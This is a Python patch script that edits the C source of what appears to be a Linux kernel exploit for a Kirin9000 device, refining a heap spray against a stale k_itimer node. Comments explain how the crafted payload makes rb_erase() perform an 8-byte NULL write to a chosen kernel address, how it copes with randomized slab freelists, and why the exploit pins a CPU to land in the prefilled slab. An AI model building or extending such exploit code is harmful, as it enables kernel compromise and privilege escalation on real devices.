p = r'E:\Kirin9000-43499\work\timer-98260\src\timer98260.c'
s = open(p, encoding='utf-8').read()

# 1. build_payload / spray_pages take the *target address* (goes to rb_left)
s = s.replace("""static void build_payload(unsigned char *buf, size_t len, uint64_t value)
{
    memset(buf, 0, len);
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t q = (node + 0x10) & (PAGE - 1);      /* rb_left within the 4K page */
        if (q + 8 <= len)
            memcpy(buf + q, &value, 8);
    }
}""",
"""/* The stale node's three qwords decide the primitive:
 *   node+0x00 (pc)       = 0   -> red, parent NULL, no WARN_ON_ONCE, rb_next()
 *                                 returns NULL so the cleanup loop stops
 *   node+0x08 (rb_right) = 0   -> takes the "child is rb_left" erase arm
 *   node+0x10 (rb_left)  = T   -> what rb_erase() dereferences: it performs
 *                                 *(u64 *)T = pc, i.e. an 8-byte NULL write
 * The payload is all zero except T at *every* slot's rb_left position, so it is
 * correct for any of the 29 slots and for either 4 KiB half of the slab
 * (SLAB_FREELIST_RANDOM makes slot choice unpredictable; see
 * work/timer-98260/payload_model.py for the exhaustive replay). */
static void build_payload(unsigned char *buf, size_t len, uint64_t target)
{
    memset(buf, 0, len);
    for (int k = 0; k < TIMER_OBJS_PER_SLAB; k++) {
        size_t node = TIMER_NODE_OFF + (size_t)k * TIMER_STRIDE;
        size_t q = (node + 0x10) & (PAGE - 1);      /* rb_left within the 4K page */
        if (q + 8 <= len)
            memcpy(buf + q, &target, 8);
    }
}""")

s = s.replace("static int spray_pages(uint64_t value, int npages)",
              "static int spray_pages(uint64_t target, int npages)")
s = s.replace("    build_payload(payload, PAGE, value);",
              "    build_payload(payload, PAGE, target);")
s = s.replace("int n = spray_pages(cfg->value, cfg->spray);",
              "int n = spray_pages(cfg->target, cfg->spray);")

# 2. round_cfg carries the target
s = s.replace("""struct round_cfg {
    uint64_t value;    /* value rb_erase() writes (0 = NULL write) */""",
              """struct round_cfg {
    uint64_t target;   /* address the payload points rb_erase() at */
    uint64_t value;    /* unused: the written value is node->pc, always 0 here */""")

# 3. main: fill cfg.target, log it
s = s.replace("""    cfg.value = 0;""", """    cfg.target = 0;
    cfg.value = 0;""")
s = s.replace("""    read_bootid(before, sizeof(before));
    logf_("slide=%#llx target=%#llx value=%#llx spray=%d prefill=%d\\n",
          g_slide, target, cfg.value, cfg.spray, cfg.prefill);""",
              """    cfg.target = target;
    pin_cpu(5);   /* same CPU as the exec thread: the victim k_itimer must come
                   * from *this* CPU's active slab, which our prefill fills */

    read_bootid(before, sizeof(before));
    logf_("slide=%#llx target=%#llx spray=%d prefill=%d rcu=%dms\\n",
          g_slide, target, cfg.spray, cfg.prefill, cfg.rcu_wait_ms);""")

open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('patched')
